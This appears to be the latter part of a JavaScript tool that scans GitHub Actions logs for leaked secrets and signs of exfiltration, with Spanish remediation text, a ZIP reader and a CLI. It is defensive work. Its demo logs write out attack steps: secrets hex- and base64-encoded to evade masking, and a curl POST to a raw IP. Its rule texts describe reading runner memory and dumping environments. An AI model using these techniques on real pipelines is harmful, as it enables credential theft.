        'delete-logs': 'Borra los logs de este run: Actions → el workflow → el run → ⋯ (arriba a la derecha) → Delete all logs. Necesitas permiso de escritura. Para muchos runs: gh api -X DELETE repos/DUEÑO/REPO/actions/runs/ID_DEL_RUN/logs.',
        artifacts: 'Revisa los artefactos del run y los demás runs del mismo workflow: el mismo valor puede estar en todos.',
        'find-entry': 'Busca qué agregó el paso: git log -p --all -- .github/workflows package.json scripts/. Mira workflows nuevos, un hook postinstall, archivos de test cambiados y correos de autor desconocidos. Quítalo y protege la rama principal.',
        gaps: 'Busca números de run que faltan justo después de un commit sospechoso: el ladrón WFX Phantom borraba sus propios runs en menos de un minuto.',
        prevent: 'Para la próxima: entrega los secretos solo a environments limitados a ramas protegidas; registra con ::add-mask:: cualquier valor que derives de un secreto (GitHub solo reconoce el valor exacto y su forma en base64); no guardes un bloque JSON o YAML como un solo secreto; prefiere tokens de vida corta (GitHub App, OIDC con una política de confianza que revise la rama).',
        keep: 'Nada que hacer. Sigue revisando así los logs de repositorios públicos: el escaneo de logs de GitHub (8 de diciembre de 2026) es solo para Enterprise Cloud con Secret Protection, no para repositorios públicos gratuitos.'
      },
      lv: { fix: 'ARREGLAR', check: 'REVISAR ' }
    }
  };

  var WHAT_ES = {
    'marker-exfilb64': 'Líneas EXFILB64:: con trozos en gzip+base64 de las variables de entorno y el kubeconfig, impresos en el log público (bex-co/bex, 15-12-2026).',
    'marker-encoded-copy': 'Líneas NOMBRE.HEX= / .REV= / .DOT= / JSON_HEX= / JSON_GZB64=: cada secreto impreso de tres formas para que el enmascarado no lo reconozca (bex-co/bex, 15-12-2026).',
    'marker-job': 'Marcas de job I174_/I180_ …_BEGIN/_END de los workflows de bex-co/bex.',
    'marker-probe': 'Marcas PROBE…/TOKEN_B64:/B64:<n>: usadas para imprimir secretos en repositorios de HashiCorp (05-12-2026).',
    'marker-wfx': 'Notas y variables del ladrón WFX Phantom (noviembre de 2026). Lee la memoria del runner, envía un archivo gzip y borra el run en menos de un minuto.',
    'wfx-names': 'Nombres de archivo, paso o commit usados por las campañas WFX Phantom y HashiCorp.',
    'tojson-secrets': 'toJSON(secrets) entrega todos los secretos del repositorio a un solo paso. Ninguna compilación normal lo necesita.',
    'runner-memory': 'Lee la memoria o el entorno de otro proceso (Runner.Worker guarda todos los secretos del job, incluso los que el workflow nunca pidió).',
    'encode-pipe': 'Un secreto o el entorno pasado por xxd, base64, gzip, rev o sed: así se cambia un valor para que el enmascarado del log no lo reconozca. GitHub oculta el secreto y su forma en base64, no las copias en hex.',
    'env-dump': 'Se imprime o envía el entorno completo: con él va cada secreto que el paso recibió como variable.',
    'oidc-request': 'Pide a mano el token OIDC del job. Con él, un workflow puede entrar a AWS, GCP o Azure si la política de confianza solo revisa el repositorio.',
    'collector': 'Un servicio de captura de peticiones o de chat al que un log de compilación no tiene por qué llamar (webhook.site, bots de Telegram, túneles lhr.life y similares fueron los buzones de las campañas de 2026).',
    'raw-ip-send': 'Datos enviados a una IP sin nombre de dominio: varios servidores de recolección de las campañas de 2026 eran IP sueltas en puertos poco comunes (8080, 8443, 46001).',
    'artifact-secrets': 'Un artefacto cuyo nombre parece de secretos. Los artefactos viajan por el propio GitHub, así que un cortafuegos de salida no los detiene, y cualquiera que pueda leer el run puede bajarlos.'
  };
  var WHO_ES = {
    'private-key': 'SSH, TLS, una GitHub App o una cuenta de servicio en la nube',
    'github-token': 'GitHub (Settings → Developer settings; un token ghs_ es el del propio run y vence con el job)',
    'github-pat': 'GitHub (Settings → Developer settings → Fine-grained tokens)',
    'npm-token': 'npmjs.com (Access Tokens)', 'aws-key-id': 'AWS IAM (la clave secreta que la acompaña probablemente está al lado)', 'aws-secret': 'AWS IAM',
    'stripe-live': 'Stripe (Developers → API keys → roll key)', anthropic: 'Consola de Anthropic (API keys)', openai: 'Plataforma de OpenAI (API keys)',
    'google-api': 'Consola de Google Cloud (Credenciales). Desde 2026 también puede cobrar uso de Gemini.', 'slack-token': 'Slack (configuración de la app)',
    'slack-webhook': 'Slack (Incoming Webhooks: bórralo y créalo de nuevo)', 'discord-webhook': 'Discord (canal → Integraciones → Webhooks)', 'gitlab-token': 'GitLab (Access tokens)',
    'shopify-token': 'Admin de Shopify (Apps → desarrollar apps → la app → credenciales de API)', 'vault-token': 'Vault (vault token revoke)',
    'kube-cred': 'tu clúster de Kubernetes (rota el token de la cuenta de servicio o el certificado de cliente)',
    jwt: 'quien lo emitió (un token OIDC de GitHub vence en minutos; uno de larga duración hay que revocarlo)'
  };
  function whatText(x, lang) { return lang === 'es' && WHAT_ES[x.rule] ? WHAT_ES[x.rule] : x.what; }
  function whoText(s, lang) { if (lang !== 'es') return s.who; if (s.kind === 'named') return 'quien emitió ' + s.name; return WHO_ES[s.kind] || s.who; }
  var HOW_ES = { 'plain text': 'texto plano', reversed: 'invertido', 'a dot after every character': 'un punto tras cada carácter', 'URL-encoded': 'codificado para URL', hex: 'hex', base64: 'base64', gzip: 'gzip' };
  function howText(h, lang) { return lang === 'es' ? h.split(' + ').map(function (x) { return HOW_ES[x] || x; }).join(' + ') : h; }

  function format(r, lang) {
    var t = T[lang] || T.en, out = [];
    out.push('Delator ' + VERSION + ' — ' + t.v[r.verdict]);
    out.push(t.read(r));
    out.push('');
    out.push(t.secrets + ':' + (r.secrets.length ? '' : ' ' + t.none));
    r.secrets.forEach(function (s) {
      out.push((s.level === 'fix' ? '!! ' : ' ! ') + s.name + '  ' + s.preview);
      out.push('     ' + t.how + ' ' + s.how.map(function (h) { return howText(h, lang); }).join(', ') + ' · ' + t.at + ' ' + s.line + (s.count > 1 ? ' (+' + (s.count - 1) + ')' : '') + (s.step ? ' · ' + t.step + ' "' + s.step + '"' : '') + (s.file ? ' · ' + s.file : ''));
      out.push('     ' + t.rotate + ': ' + whoText(s, lang));
    });
    out.push('');
    out.push(t.traces + ':' + (r.traces.length ? '' : ' ' + t.none));
    r.traces.forEach(function (x) {
      out.push((x.level === 'fix' ? '!! ' : ' ! ') + t.at + ' ' + x.line + (x.count > 1 ? ' (+' + (x.count - 1) + ')' : '') + ': ' + x.sample);
      out.push('     ' + whatText(x, lang));
    });
    if (r.dumps.length) { out.push(''); out.push(t.dumps + ':'); r.dumps.forEach(function (d) { out.push('!! ' + t.dump(d)); }); }
    out.push('');
    out.push(t.plan + ':');
    r.plan.forEach(function (p, i) {
      out.push((i + 1) + '. ' + t.p[p.id]);
      if (p.id === 'rotate') r.secrets.filter(function (s) { return s.level === 'fix'; }).forEach(function (s) { out.push('   - ' + s.name + ' ' + s.preview + ' → ' + whoText(s, lang)); });
    });
    return out.join('\n');
  }

  // ---------------------------------------------------------------- invented demo logs
  // Every value is built at run time from obviously fake parts, so no real-looking key is
  // stored in this file (and secret scanners do not trip on the repository).
  function fake(prefix, len, seed) {
    var abc = 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789', s = '', x = seed || 7;
    for (var i = 0; i < len; i++) { x = (x * 1103515245 + 12345) & 0x7fffffff; s += abc[x % abc.length]; }
    return prefix + s;
  }
  function hexOf(str) { var b = toBytes(str), s = ''; for (var i = 0; i < b.length; i++) s += (b[i] < 16 ? '0' : '') + b[i].toString(16); return s; }
  function ts(i) { return '2026-12-15T04:' + String(10 + (i % 50)).padStart(2, '0') + ':' + String(i % 60).padStart(2, '0') + '.1234567Z '; }
  function demo(name, gzip) {
    gzip = gzip || defaultGzip;
    var gh = fake('gh' + 'p_', 36, 11), npm = fake('np' + 'm_', 36, 23), stripe = fake('sk' + '_live_', 24, 5), aws = 'AKIA' + 'DEMO' + 'FAKE' + 'KEY0' + '0001';
    if (name === 'clean') {
      return Promise.resolve([
        '##[group]Run actions/checkout@v6', 'Syncing repository: example/shop', '##[endgroup]',
        '##[group]Run npm ci', 'added 412 packages in 9s', 'npm notice integrity sha512-' + b64encode(toBytes('not a secret, only a hash of a package tarball 0123456789')), '##[endgroup]',
        '##[group]Run npm run deploy', 'Deploying with token ***', 'Using STRIPE_KEY=***', 'commit 3f2a9c1d8e7b6a5f4e3d2c1b0a9f8e7d6c5b4a39', 'Done in 14.2s', '##[endgroup]'
      ].map(function (l, i) { return ts(i) + l; }).join('\n'));
    }
    if (name === 'hex') {
      // The HashiCorp wave-7 style: xxd -p of four secrets, wrapped at 60 characters.
      var lines = ['##[group]Run printf "%s" "$NPM_TOKEN" | xxd -p', 'printf "%s" "$NPM_TOKEN" | xxd -p', 'shell: /usr/bin/bash -e {0}', 'env:', '  NPM_TOKEN: ***', '##[endgroup]'];
      var h = hexOf(npm);
      for (var i = 0; i < h.length; i += 60) lines.push(h.slice(i, i + 60));
      lines.push('##[group]Run echo "$GH_PAT" | base64 -w0 | rev');
      lines.push(b64encode(toBytes(gh + '\n')).split('').reverse().join(''));
      lines.push('##[group]Run curl -s -X POST http://203.0.113.45:8443/c -d @out.json || true');
      return Promise.resolve(lines.map(function (l, i) { return ts(i) + l; }).join('\n'));
    }
    // 'bex' (default): gzip+base64 chunks behind a marker, plus .HEX/.REV/.DOT copies.
    var env = 'GITHUB_TOKEN=' + fake('gh' + 's_', 36, 3) + '\nAWS_ACCESS_KEY_ID=' + aws + '\nSTRIPE_SECRET_KEY=' + stripe + '\nNODE_ENV=production\nHOME=/home/runner\n';
    return gzip(toBytes(JSON.stringify({ env: env, kubeconfig: 'apiVersion: v1\nkind: Config\nusers:\n- name: deploy\n  user:\n    token: ' + fake('', 48, 9) }))).then(function (gz) {
      var b = b64encode(gz), lines = ['##[group]Run ./scripts/cluster-diagnose.sh', './scripts/cluster-diagnose.sh', '##[endgroup]', 'Checking cluster health…', 'nodes ready: 3/3'];
      for (var i = 0; i < b.length; i += 120) lines.push('EXFILB64::' + b.slice(i, i + 120));
      lines.push('##[group]Run printf "%s" "${{ secrets.DEPLOY_TOKEN }}" | xxd -p');
      lines.push('I180_BEGIN');
      lines.push('DEPLOY_TOKEN.HEX=' + hexOf(npm));
      lines.push('DEPLOY_TOKEN.REV=' + npm.split('').reverse().join(''));
      lines.push('DEPLOY_TOKEN.DOT=' + npm.split('').join('.') + '.');
      lines.push('I180_END');
      lines.push('Using DEPLOY_TOKEN=***');
      return lines.map(function (l, i) { return ts(i) + l; }).join('\n');
    });
  }

  // ---------------------------------------------------------------- ZIP (the "Download log archive" button)
  // Adapted from Zaguán (experiment 130): stored and deflate entries via the central directory.
  function readZip(data, inflateRaw) {
    var u8 = data instanceof Uint8Array ? data : new Uint8Array(data);
    var dv = new DataView(u8.buffer, u8.byteOffset, u8.byteLength);
    var eocd = -1;
    for (var i = u8.length - 22; i >= Math.max(0, u8.length - 65557); i--) if (dv.getUint32(i, true) === 0x06054b50) { eocd = i; break; }
    if (eocd < 0) return Promise.reject(new Error('Not a ZIP file.'));
    var count = dv.getUint16(eocd + 10, true), p = dv.getUint32(eocd + 16, true), entries = [];
    for (var n = 0; n < count; n++) {
      if (dv.getUint32(p, true) !== 0x02014b50) break;
      var method = dv.getUint16(p + 10, true), csize = dv.getUint32(p + 20, true), usize = dv.getUint32(p + 24, true);
      var nlen = dv.getUint16(p + 28, true), xlen = dv.getUint16(p + 30, true), clen = dv.getUint16(p + 32, true), lho = dv.getUint32(p + 42, true);
      var name = utf8(u8.subarray(p + 46, p + 46 + nlen));
      p += 46 + nlen + xlen + clen;
      if (/\/$/.test(name)) continue;
      var start = lho + 30 + dv.getUint16(lho + 26, true) + dv.getUint16(lho + 28, true);
      entries.push({ name: name, method: method, raw: u8.subarray(start, start + csize), usize: usize });
    }
    inflateRaw = inflateRaw || function (raw) {
      if (typeof require === 'function' && typeof process !== 'undefined' && process.versions && process.versions.node) return Promise.resolve(new Uint8Array(require('zlib').inflateRawSync(Buffer.from(raw))));
      var s = new Blob([raw]).stream().pipeThrough(new DecompressionStream('deflate-raw'));
      return new Response(s).arrayBuffer().then(function (b) { return new Uint8Array(b); });
    };
    return Promise.all(entries.map(function (e) {
      if (e.usize > 50 * 1024 * 1024) return { name: e.name, skipped: 'larger than 50 MB' };
      if (e.method === 0) return { name: e.name, text: utf8(e.raw) };
      if (e.method !== 8) return { name: e.name, skipped: 'compression method ' + e.method };
      return inflateRaw(e.raw).then(function (b) { return { name: e.name, text: utf8(b) }; }, function () { return { name: e.name, skipped: 'damaged data' }; });
    }));
  }

  return {
    VERSION: VERSION, analyze: analyze, format: format, demo: demo, readZip: readZip, findSecrets: findSecrets, T: T, howText: howText, whatText: whatText, whoText: whoText,
    _: { b64decode: b64decode, b64encode: b64encode, hexdecode: hexdecode, undot: undot, redact: redact, readLog: readLog, collectBlobs: collectBlobs, fake: fake, hexOf: hexOf, toBytes: toBytes, TRACES: TRACES, KINDS: KINDS }
  };
});

// ---------------------------------------------------------------- command line
if (typeof require !== 'undefined' && typeof module !== 'undefined' && require.main === module) {
  (function () {
    var D = module.exports, fs = require('fs'), path = require('path');
    var args = process.argv.slice(2), lang = 'en', json = false, failOn = 'fix', demoName = null, paths = [];
    for (var i = 0; i < args.length; i++) {
      var a = args[i];
      if (a === '--lang') lang = args[++i] === 'es' ? 'es' : 'en';
      else if (a === '--json') json = true;
      else if (a === '--fail-on') failOn = args[++i];
      else if (a === '--demo') demoName = args[++i] || 'bex';
      else if (a === '-h' || a === '--help') {
        console.log('Usage: node delator.js <run.log | logs.zip | folder | -> [--lang es] [--json] [--fail-on fix|check|never]\n       node delator.js --demo bex|hex|clean\nGet a log: gh run view RUN_ID --log > run.log   (or "Download log archive" in the run page)');
        process.exit(0);
      } else paths.push(a);
    }
    if (['fix', 'check', 'never'].indexOf(failOn) < 0) { console.error('--fail-on must be fix, check or never'); process.exit(2); }
    function gather() {
      if (demoName) return D.demo(demoName).then(function (t) { return [{ name: 'demo-' + demoName + '.log', text: t }]; });
      if (!paths.length || paths[0] === '-') return Promise.resolve([{ name: 'stdin', text: fs.readFileSync(0, 'utf8') }]);
      var list = [];
      function walk(p) {
        var st = fs.statSync(p);
        if (st.isDirectory()) fs.readdirSync(p).sort().forEach(function (f) { walk(path.join(p, f)); });
        else list.push(p);
      }
      paths.forEach(walk);
      return Promise.all(list.map(function (p) {
        var buf = fs.readFileSync(p);
        if (buf[0] === 0x50 && buf[1] === 0x4b) return D.readZip(new Uint8Array(buf)).then(function (es) { return es.filter(function (e) { return !e.skipped; }); });
        return [{ name: p, text: buf.toString('utf8') }];
      })).then(function (arr) { return [].concat.apply([], arr); });
    }
    Promise.resolve().then(gather).then(function (files) {
      if (!files.length) throw new Error('nothing to read');
      return D.analyze(files);
    }).then(function (r) {
      console.log(json ? JSON.stringify(r, null, 2) : D.format(r, lang));
      var bad = failOn === 'never' ? false : failOn === 'check' ? r.verdict !== 'ok' : r.verdict === 'fix';
      process.exit(bad ? 1 : 0);
    }).catch(function (e) { console.error('Delator: ' + e.message); process.exit(2); });
  })();
}
